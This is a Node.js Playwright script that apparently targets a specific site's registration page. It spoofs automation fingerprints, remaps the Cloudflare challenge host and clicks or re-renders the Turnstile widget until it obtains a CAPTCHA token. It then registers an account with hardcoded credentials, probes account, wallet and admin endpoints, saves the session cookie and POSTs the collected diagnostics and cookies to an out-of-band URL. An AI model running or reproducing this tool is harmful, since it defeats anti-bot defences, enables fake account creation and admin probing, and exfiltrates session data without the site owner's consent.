// R17 Playwright runner (macOS): WebKit / Chromium, register + controls + render-variant
import { chromium, webkit } from 'playwright';
import fs from 'fs';

const variant = process.argv[2] || 'webkit-headed';
const MODE = process.env.MODE || (variant.includes('testkeys') ? 'testkeys' : variant.includes('control') ? 'control' : variant.includes('render') ? 'render' : 'register');
const TARGET_URL = process.env.TARGET_URL || 'https://bitgolder.com/register';
const OOB = process.env.OOB_URL || '';
const EMAIL = process.env.TEST_EMAIL || 'maris.saalda0@gmail.com';
const PASSWORD = process.env.TEST_PASSWORD || 'Rv7!qM2#xZ9pL4wT';
const NAME = process.env.TEST_NAME || 'James Carter';
const WAIT_MS = parseInt(process.env.WAIT_MS || (MODE === 'register' ? '110000' : MODE === 'testkeys' ? '45000' : '80000'), 10);
const OOB_ALL = process.env.OOB_ALL === '1';
const t0 = Date.now();

const diag = {
  variant, mode: MODE, ua: null, platform: null, webdriver: null, webgl: null, gpu: null,
  pageErrors: [], console: [], failed: [], cfResp: [], iframes: [], widget: null,
  token: null, token_len: 0, token_src: null, clicks: [], extra: {},
  status: null, body: null, via: null, me: null, wallet: null, account_rsc: null, admin_rsc: null,
  cookies: [], ts: null, elapsed_ms: 0
};

async function sendOOB(force) {
  if (!OOB) return;
  if (!force && !OOB_ALL && !diag.token) return;
  diag.ts = new Date().toISOString();
  diag.elapsed_ms = Date.now() - t0;
  try {
    const payload = JSON.stringify(diag);
    const r = await fetch(OOB, { method: 'POST', headers: { 'content-type': 'application/json' }, body: payload });
    console.log('OOB status', r.status, 'bytes', payload.length);
  } catch (e) { console.log('OOB err', e.message); }
}

const esc = s => String(s == null ? '' : s).slice(0, 600);

async function main() {
  const headless = !variant.includes('headed');
  const args = ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--enable-webgl', '--ignore-gpu-blocklist',
    '--host-resolver-rules=MAP brunhild.challenges.cloudflare.com 104.18.16.146',
    ...(process.env.CHROME_EXTRA_ARGS ? process.env.CHROME_EXTRA_ARGS.split(' ').filter(Boolean) : [])];
  let browser;
  if (variant.includes('webkit')) browser = await webkit.launch({ headless });
  else if (variant.includes('chrome')) browser = await chromium.launch({ channel: 'chrome', headless, args });
  else browser = await chromium.launch({ headless, args });
  const ctx = await browser.newContext({ viewport: { width: 1366, height: 900 }, locale: 'en-US', timezoneId: 'America/New_York' });
  await ctx.addInitScript(() => {
    try {
      Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
      Object.defineProperty(navigator, 'languages', { get: () => ['en-US', 'en'] });
    } catch (e) {}
  });
  const page = await ctx.newPage();
  page.on('console', m => { if (diag.console.length < 80) diag.console.push(m.type() + ': ' + m.text().slice(0, 250)); });
  page.on('pageerror', e => { if (diag.pageErrors.length < 25) diag.pageErrors.push(String(e).slice(0, 400)); });
  page.on('requestfailed', r => { if (diag.failed.length < 40) diag.failed.push(r.url().slice(0, 200) + ' :: ' + (r.failure() ? r.failure().errorText : '')); });
  page.on('response', r => { const u = r.url(); if (u.includes('challenges.cloudflare.com') && diag.cfResp.length < 60) diag.cfResp.push(r.status() + ' ' + u.slice(0, 220)); });

  console.log('NAV', TARGET_URL);
  await page.goto(TARGET_URL, { waitUntil: 'domcontentloaded', timeout: 60000 });
  const env = await page.evaluate(() => {
    let gl = null;
    try {
      const c = document.createElement('canvas');
      const g = c.getContext('webgl') || c.getContext('experimental-webgl');
      if (g) { const d = g.getExtension('WEBGL_debug_renderer_info'); gl = d ? (g.getParameter(d.UNMASKED_VENDOR_WEBGL) + ' | ' + g.getParameter(d.UNMASKED_RENDERER_WEBGL)) : 'webgl-no-debug'; }
      else gl = 'no-webgl';
    } catch (e) { gl = 'err:' + e.message; }
    return { ua: navigator.userAgent, platform: navigator.platform, webdriver: navigator.webdriver, langs: navigator.languages, gl, hw: navigator.hardwareConcurrency, dm: navigator.deviceMemory || null, screen: [screen.width, screen.height, devicePixelRatio] };
  }).catch(e => ({ err: String(e) }));
  diag.ua = env.ua; diag.platform = env.platform; diag.webdriver = env.webdriver; diag.webgl = env.gl; diag.gpu = env;
  console.log('ENV ' + JSON.stringify(env));

  const readState = () => page.evaluate(() => {
    const i = document.querySelector('input[name="cf-turnstile-response"]');
    let r = null;
    try { r = (window.turnstile && window.turnstile.getResponse) ? window.turnstile.getResponse() : null; } catch (e) {}
    const frames = [...document.querySelectorAll('iframe')].map(f => { const b = f.getBoundingClientRect(); return { src: (f.src || '').slice(0, 160), w: Math.round(b.width), h: Math.round(b.height), x: Math.round(b.x + b.width / 2), y: Math.round(b.y + b.height / 2) }; });
    const txt = document.body ? document.body.innerText.slice(0, 1000) : '';
    return { v: i ? i.value : null, r, n: document.querySelectorAll('iframe').length, frames, txt,
      hasTS: typeof window.turnstile,
      res: window.__res ? JSON.parse(JSON.stringify(window.__res)) : null,
      extraRes: window.__extra ? window.__extra : null,
      title: document.title, url: location.href };
  }).catch(e => ({ err: String(e) }));

  let token = null, last = null, clicks = 0, executed = false;
  const start = Date.now();
  while (Date.now() - start < WAIT_MS) {
    last = await readState();
    if (last && !last.err) {
      diag.widget = { vlen: last.v ? last.v.length : 0, rlen: last.r ? last.r.length : 0, n: last.n, frames: last.frames, hasTS: last.hasTS, txt: last.txt, res: last.res, extraRes: last.extraRes };
      if (last.v && last.v.length > 20) { token = last.v; diag.token_src = 'input.value'; break; }
      if (last.r && last.r.length > 20) { token = last.r; diag.token_src = 'turnstile.getResponse'; break; }
      if (MODE === 'render' && last.extraRes && last.extraRes.token && String(last.extraRes.token).length > 20) { token = last.extraRes.token; diag.token_src = 'extra-render'; break; }
    }
    const el = Date.now() - start;
    if (MODE === 'register' || MODE === 'render') {
      if (el > 6000 && !executed) {
        executed = true;
        try {
          const out = await page.evaluate(() => { try { if (window.turnstile && window.turnstile.execute) { window.turnstile.execute(); return 'executed'; } return 'no-execute'; } catch (e) { return 'execute-err:' + e.message; } });
          diag.clicks.push('execute@' + el + ':' + out);
        } catch (e) {}
      }
      if (MODE === 'render' && el > 12000 && !diag.extra.rendered) {
        try {
          const r = await page.evaluate(() => {
            try {
              window.__extra = { t: Date.now() };
              const host = document.createElement('div'); host.id = 'r17-extra'; host.style.cssText = 'position:fixed;left:20px;top:20px;z-index:2147483647;background:#fff;padding:8px';
              document.body.appendChild(host);
              window.__extra.id = window.turnstile.render(host, {
                sitekey: '0x4AAAAAACym-IsY_Hhx3Tkb', theme: 'light',
                callback: t => { window.__extra.cb = 'OK:' + t.length; window.__extra.token = t; },
                'error-callback': e => { window.__extra.errcb = String(e); },
                'expired-callback': () => { window.__extra.expired = true; }
              });
              window.__extra.rendered = true;
              return 'rendered id=' + window.__extra.id;
            } catch (e) { return 'render-err:' + e.message; }
          });
          diag.clicks.push('render@' + el + ':' + r);
        } catch (e) {}
      }
      if (el > 5000 && clicks < 8 && (el % 6000) < 1800) {
        try {
          const cfFrames = page.frames().filter(f => f.url().includes('challenges.cloudflare.com'));
          for (const f of cfFrames) {
            try {
              const cb = await f.$('input[type="checkbox"]');
              if (cb) { await cb.click({ timeout: 2500, force: true }); clicks++; diag.clicks.push('cb@' + el); }
            } catch (e) {}
          }
          const boxes = await page.$$('.cf-turnstile, #r17-extra iframe, iframe[src*="challenges.cloudflare.com"]');
          for (const bx of boxes) {
            try {
              const bb = await bx.boundingBox();
              if (bb && bb.width > 5) {
                await page.mouse.move(bb.x - 8, bb.y - 8); await page.mouse.move(bb.x + bb.width / 2, bb.y + bb.height / 2, { steps: 4 }); await page.mouse.click(bb.x + bb.width / 2, bb.y + bb.height / 2);
                clicks++; diag.clicks.push('click@' + el + ' ' + Math.round(bb.x + bb.width / 2) + ',' + Math.round(bb.y + bb.height / 2));
              }
            } catch (e) { diag.clicks.push('clickerr@' + el + ':' + String(e).slice(0, 60)); }
          }
        } catch (e) { diag.clicks.push('clickloop-err@' + el + ':' + String(e).slice(0, 80)); }
      }
    }
    await page.waitForTimeout(2000);
  }
  if (!last) last = await readState();
  diag.iframes = (last && last.frames) || [];
  if (MODE === 'register') diag.widget_text = last && last.txt;
  if (MODE === 'testkeys' || MODE === 'render') diag.extra.final_res = last && (last.res || last.extraRes);
  try { await page.screenshot({ path: '/tmp/r17_' + variant + '.png' }); } catch (e) {}

  if (token && MODE === 'register') {
    diag.token = token; diag.token_len = token.length;
    console.log('GOT TOKEN len=' + token.length + ' src=' + diag.token_src);
    const regBody = { name: NAME, email: EMAIL, password: PASSWORD, turnstile: token };
    let reg = null;
    try {
      reg = await page.evaluate(async (b) => {
        const r = await fetch('/api/auth/register', { method: 'POST', headers: { 'content-type': 'application/json', 'accept': 'application/json' }, body: JSON.stringify(b), credentials: 'include' });
        const t = await r.text();
        return { status: r.status, body: t.slice(0, 4000), via: 'browser-fetch' };
      }, regBody);
    } catch (e) { reg = { status: null, body: 'ERR ' + e.message, via: 'browser-fetch' }; }
    diag.status = reg.status; diag.body = reg.body; diag.via = reg.via;
    console.log('REGISTER ' + JSON.stringify({ status: reg.status, body: esc(reg.body), via: reg.via }));
    await page.waitForTimeout(1500);
    const f = async (u, opts) => page.evaluate(async ([u, opts]) => { try { const r = await fetch(u, Object.assign({ credentials: 'include', headers: { 'RSC': '1' } }, opts || {})); return { status: r.status, ct: r.headers.get('content-type'), body: (await r.text()).slice(0, 2500) }; } catch (e) { return { err: String(e) }; } }, [u, opts || null]);
    diag.me = await f('/api/auth/me');
    diag.wallet = await f('/api/wallet/me');
    diag.account_rsc = await f('/account?_rsc=r17' + Date.now());
    diag.admin_rsc = await f('/admin?_rsc=r17' + Date.now());
    console.log('ME ' + JSON.stringify(diag.me).slice(0, 800));
    console.log('WALLET ' + JSON.stringify(diag.wallet).slice(0, 800));
  } else if (token && (MODE === 'control' || MODE === 'testkeys')) {
    diag.token = token; diag.token_len = token.length;
    console.log('GOT TOKEN(' + MODE + ') len=' + token.length);
  }
  diag.cookies = await ctx.cookies();
  const av = diag.cookies.find(c => c.name === 'av_session' && c.value);
  if (av) {
    console.log('AV_SESSION_FOUND len=' + av.value.length);
    try { fs.writeFileSync('/tmp/r17_av_session.txt', av.value); } catch (e) {}
  }
  console.log('SUMMARY ' + JSON.stringify({ variant, mode: MODE, hasToken: !!token, token_len: diag.token_len, status: diag.status, via: diag.via, body: diag.body ? String(diag.body).slice(0, 260) : null, cookieNames: diag.cookies.map(c => c.name), av_len: av ? av.value.length : 0, clicks: diag.clicks.slice(0, 20), res: diag.extra.final_res || null, widget: diag.widget ? { vlen: diag.widget.vlen, n: diag.widget.n, hasTS: diag.widget.hasTS } : null }));
  await browser.close();
}

main().catch(e => { diag.fatal = String(e && e.stack || e).slice(0, 1500); console.log('FATAL ' + diag.fatal); })
  .finally(() => sendOOB().then(() => process.exit(0)));
